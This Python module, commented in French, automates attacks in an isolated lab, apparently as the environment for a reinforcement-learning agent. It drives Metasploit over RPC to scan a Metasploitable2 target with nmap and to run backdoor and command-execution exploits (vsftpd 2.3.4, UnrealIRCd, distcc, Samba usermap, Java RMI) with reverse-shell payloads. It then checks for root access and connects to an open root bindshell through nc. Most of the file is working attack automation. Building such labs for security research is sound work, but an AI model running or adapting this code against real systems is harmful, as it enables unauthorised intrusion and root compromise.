"""
LabController : execute les actions reelles sur le labo
(Kali -> Metasploitable2) et renvoie un resultat structure.

Hypothese actuelle (A CONFIRMER AVEC AYMAN) : ce module tourne
DIRECTEMENT SUR KALI, car labnet (Internal Network) isole
volontairement le host Windows du labo (aucun chemin reseau
host -> Kali, confirme par le timeout SSH precedent).

Consequence concrete : le reset() par snapshot VirtualBox
(VBoxManage, outil cote host) NE PEUT PAS etre declenche
depuis ce code tant qu'aucun canal host<->Kali n'est choisi.
Pour l'instant reset() est un point d'arret MANUEL explicite.

Piste a discuter plus tard pour automatiser : VBoxManage
guestcontrol, lance depuis le host, qui utilise le canal
Guest Additions (hors reseau) plutot que SSH.

Pre-requis sur Kali avant utilisation :
  - msfrpcd doit tourner : msfrpcd -P <mot_de_passe> -S -a 127.0.0.1 -p 55553
  - nmap installe (deja le cas sur Kali)
  - pip/uv : pymetasploit3
"""

import subprocess
import xml.etree.ElementTree as ET
from dataclasses import dataclass

from pymetasploit3.msfrpc import MsfRpcClient

from action_mapping import (
    TARGET_IP, OBS_FLAGS, MONITORED_PORTS,
    ACCESS_NONE, ACCESS_USER, ACCESS_ROOT,
    Observation,
)


@dataclass
class ActionResult:
    success: bool
    info: str


import time


class LabController:
    def __init__(self, msf_password: str, msf_port: int = 55553):
        self.client = MsfRpcClient(msf_password, port=msf_port, ssl=True)
        self.known_flags = {name: False for name in OBS_FLAGS}
        self.access_level = ACCESS_NONE
        self.session_id = None

    def recon_scan(self) -> ActionResult:
        """Scan nmap local : Kali est l'attaquant, nmap tourne directement ici."""
        xml_path = "/tmp/rl_lab_scan.xml"
        ports = ",".join(str(p) for p in MONITORED_PORTS)
        cmd = ["nmap", "-sV", "-p", ports, "-oX", xml_path, TARGET_IP]
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
        if result.returncode != 0:
            return ActionResult(False, f"nmap a echoue : {result.stderr}")

        new_info = False
        tree = ET.parse(xml_path)
        for port_el in tree.findall(".//port"):
            port_id = int(port_el.get("portid"))
            state = port_el.find("state")
            is_open = state is not None and state.get("state") == "open"
            flag_name = f"port_{port_id}_open"
            if flag_name in self.known_flags:
                if is_open and not self.known_flags[flag_name]:
                    new_info = True
                self.known_flags[flag_name] = is_open

        return ActionResult(True, "scan termine" + (" (nouvelle info)" if new_info else ""))

    def _run_exploit(self, module_path: str, payload: str = None) -> ActionResult:
        # payload ignore : le payload par defaut du module fonctionne une fois
        # LHOST defini (les noms type cmd/unix/interact ne sont plus valides dans
        # msf 6.5). On pilote msf via l'API console, fiable pour obtenir des
        # sessions (contrairement a module.execute pour les exploits "command").
        kali_lhost = "192.168.56.10"
        sessions_before = set(self.client.sessions.list.keys())
        console = self.client.consoles.console()
        try:
            self._console_run(console, "use exploit/" + module_path)
            self._console_run(console, "set RHOSTS " + TARGET_IP)
            self._console_run(console, "set LHOST " + kali_lhost)
            self._console_run(console, "run -z", wait=3)
        finally:
            try:
                self.client.consoles.destroy(console.cid)
            except Exception:
                pass
        for _ in range(20):
            new_ids = set(self.client.sessions.list.keys()) - sessions_before
            if new_ids:
                sid = sorted(new_ids)[0]
                self.session_id = sid
                self.access_level = self._check_session_access(sid)
                niveau = "root" if self.access_level == ACCESS_ROOT else "user"
                return ActionResult(True, "session " + str(sid) + " ouverte (" + niveau + ")")
            time.sleep(1)
        return ActionResult(False, "pas de session obtenue")

    def _console_run(self, console, cmd, wait=1):
        console.write(cmd + chr(10))
        time.sleep(wait)
        out = ""
        for _ in range(30):
            r = console.read()
            out += r.get("data", "")
            if not r.get("busy", False):
                break
            time.sleep(1)
        return out

    def _check_session_access(self, sid) -> int:
        try:
            info = self.client.sessions.list.get(str(sid), {})
            sess = self.client.sessions.session(sid)
            if info.get("type") == "meterpreter":
                sess.write("getuid" + chr(10))
                time.sleep(1.5)
                out = sess.read()
                return ACCESS_ROOT if "root" in out.lower() else ACCESS_USER
            sess.write("id" + chr(10))
            time.sleep(1.5)
            out = sess.read()
            return ACCESS_ROOT if "uid=0" in out else ACCESS_USER
        except Exception:
            return ACCESS_USER

    def exploit_vsftpd_234(self) -> ActionResult:
        return self._run_exploit("unix/ftp/vsftpd_234_backdoor", "cmd/unix/interact")

    def exploit_unrealircd(self) -> ActionResult:
        return self._run_exploit("unix/irc/unreal_ircd_3281_backdoor", "cmd/unix/reverse")

    def exploit_distcc(self) -> ActionResult:
        return self._run_exploit("unix/misc/distcc_exec", "cmd/unix/reverse")

    def exploit_samba_usermap(self) -> ActionResult:
        return self._run_exploit("multi/samba/usermap_script", "cmd/unix/reverse")

    def exploit_java_rmi(self) -> ActionResult:
        return self._run_exploit("multi/misc/java_rmi_server", "java/meterpreter/reverse_tcp")

    def connect_bindshell_1524(self) -> ActionResult:
        """Port 1524 sur Metasploitable2 est un shell root ouvert sans auth."""
        cmd = f"echo id | nc -w 3 {TARGET_IP} 1524"
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=10)
        if "uid=0" in result.stdout:
            self.access_level = ACCESS_ROOT
            return ActionResult(True, "acces root direct obtenu (bindshell 1524)")
        return ActionResult(False, "bindshell indisponible ou deja ferme")

    def check_access(self) -> ActionResult:
        if self.session_id is None:
            return ActionResult(False, "aucune session active")
        session = self.client.sessions.session(self.session_id)
        output = ("uid=0" if self._check_session_access(self.session_id)==ACCESS_ROOT else "")
        if "uid=0" in output:
            self.access_level = ACCESS_ROOT
            return ActionResult(True, "root confirme")
        return ActionResult(True, f"acces utilisateur confirme : {output.strip()}")

    def reset(self):
        # Soft-reset : tuer les sessions msf existantes re-rend la cible
        # exploitable, sans restaurer le snapshot a chaque episode.
        try:
            for sid in list(self.client.sessions.list.keys()):
                try:
                    self.client.call("session.stop", [str(sid)])
                except Exception:
                    pass
        except Exception:
            pass
        time.sleep(1)
        self.known_flags = {name: False for name in self.known_flags}
        self.access_level = ACCESS_NONE
        self.session_id = None

    def get_observation(self) -> Observation:
        flags = [int(self.known_flags[name]) for name in OBS_FLAGS]
        return Observation(flags=flags, access_level=self.access_level,
                            session_active=self.session_id is not None)
